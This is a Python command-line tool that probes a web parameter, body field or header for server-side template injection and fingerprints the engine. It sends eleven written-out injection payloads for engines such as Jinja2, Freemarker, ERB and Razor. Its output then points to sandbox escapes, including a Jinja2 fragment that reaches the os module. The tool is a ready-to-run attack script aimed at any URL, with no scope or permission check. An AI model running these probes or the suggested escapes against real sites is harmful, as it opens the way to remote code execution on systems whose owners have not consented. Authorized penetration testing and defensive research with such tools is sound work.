#!/usr/bin/env python3
"""Probe a FUZZ parameter for server-side template injection and guess the engine.

  python ssti_probe.py "http://t.tld/search?q=FUZZ"
  python ssti_probe.py "http://t.tld/note" --data "body=FUZZ" --cookie "session=abc"
  python ssti_probe.py "http://t.tld/api" --data '{"name":"FUZZ"}' -H "Content-Type: application/json"

Every payload multiplies 1337 by something, so the expected result (9359) is
unlikely to appear by accident. A payload that evaluates shows 9359 without
showing the raw payload; one that is only reflected shows the payload itself.
"""
import argparse
import secrets
import sys
from urllib.parse import quote

import requests

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

PRODUCT = "9359"          # 1337 * 7
STRING_PRODUCT = "7777777"  # '7' * 7 in Jinja2

PAYLOADS = [
    ("{{1337*7}}", PRODUCT, "Jinja2 / Twig / Nunjucks / Tornado"),
    ("{{7*'7'}}", STRING_PRODUCT, "Jinja2 only (Twig gives 49)"),
    ("${1337*7}", PRODUCT, "Freemarker / JSP EL / Spring / Thymeleaf"),
    ("#{1337*7}", PRODUCT, "Ruby (ERB / Slim)"),
    ("<%= 1337*7 %>", PRODUCT, "ERB / EJS / ASP"),
    ("{1337*7}", PRODUCT, "Smarty / generic braces"),
    ("[[${1337*7}]]", PRODUCT, "Thymeleaf"),
    ("@(1337*7)", PRODUCT, "Razor"),
    ("<#assign x=1337*7>${x}", PRODUCT, "Freemarker"),
    ("{{= 1337*7 }}", PRODUCT, "doT"),
    ("${{1337*7}}", PRODUCT, "Handlebars-ish / Go template"),
]


def parse_cookie(raw):
    jar = {}
    for part in (raw or "").split(";"):
        if "=" in part:
            key, value = part.split("=", 1)
            jar[key.strip()] = value.strip()
    return jar


def parse_headers(items):
    headers = {}
    for item in items or []:
        if ":" in item:
            key, value = item.split(":", 1)
            headers[key.strip()] = value.strip()
    return headers


def main():
    ap = argparse.ArgumentParser(description="SSTI probe / engine fingerprint")
    ap.add_argument("url", help="URL containing FUZZ")
    ap.add_argument("--data", help="request body, FUZZ may appear here instead")
    ap.add_argument("--method", help="default GET, or POST when --data is given")
    ap.add_argument("--cookie", help='"a=b; c=d"')
    ap.add_argument("-H", "--header", action="append", metavar="K: V")
    ap.add_argument("--no-encode", action="store_true", help="send FUZZ raw in the URL")
    ap.add_argument("--payload", action="append", help="extra payload to try (expected 9359)")
    ap.add_argument("--timeout", type=float, default=10)
    ap.add_argument("--delay", type=float, default=0.0)
    args = ap.parse_args()

    headers_base = parse_headers(args.header)
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (ssti-probe)"})
    if args.cookie:
        session.cookies.update(parse_cookie(args.cookie))
    method = args.method or ("POST" if args.data else "GET")

    def send(value):
        url, data = args.url, args.data
        headers = dict(headers_base)
        if "FUZZ" in url:
            url = url.replace("FUZZ", value if args.no_encode else quote(value, safe=""))
        elif data and "FUZZ" in data:
            data = data.replace("FUZZ", value)
        elif any("FUZZ" in header for header in headers.values()):
            headers = {key: header.replace("FUZZ", value) for key, header in headers.items()}
        else:
            sys.exit("put FUZZ in the URL, --data or a header value")
        if args.delay:
            import time
            time.sleep(args.delay)
        return session.request(method, url, data=data, headers=headers,
                               timeout=args.timeout, allow_redirects=True)

    canary = f"sstiprobe{secrets.token_hex(4)}"
    baseline = send(canary).text
    print(f"target: {method} {args.url}")
    print(f"canary: {canary}\n")

    payloads = list(PAYLOADS)
    for extra in args.payload or []:
        payloads.append((extra, PRODUCT, "custom"))

    print(f"{'payload':<28} {'status':<7} {'reflected':<10} {'evaluated':<10} hint")
    hits = []
    for payload, expected, hint in payloads:
        response = send(payload)
        text = response.text
        reflected = payload in text
        evaluated = expected in text and expected not in baseline
        if evaluated:
            hits.append(hint)
        print(f"{payload[:27]:<28} {response.status_code:<7} "
              f"{str(reflected):<10} {str(evaluated):<10} {hint}")

    print()
    if hits:
        print("evaluated payloads point at:")
        for hint in dict.fromkeys(hits):
            print(f"  - {hint}")
        print("\nNext: confirm with {{7*7}} -> 49, then try sandbox escapes from the")
        print("cheatsheet ({{ cycler.__init__.__globals__.os }}, config, self, ...).")
    else:
        print("no evaluation seen. If the payload is reflected raw, the template engine")
        print("may not be server-side (check the browser). If everything is encoded,")
        print("try a different parameter, a header, or a JSON body.")

    print("\nNotes: reflected but not evaluated = the app just echoes input;")
    print("evaluated but not reflected = blind SSTI, try ${7*7} in errors or a time payload.")


if __name__ == "__main__":
    main()
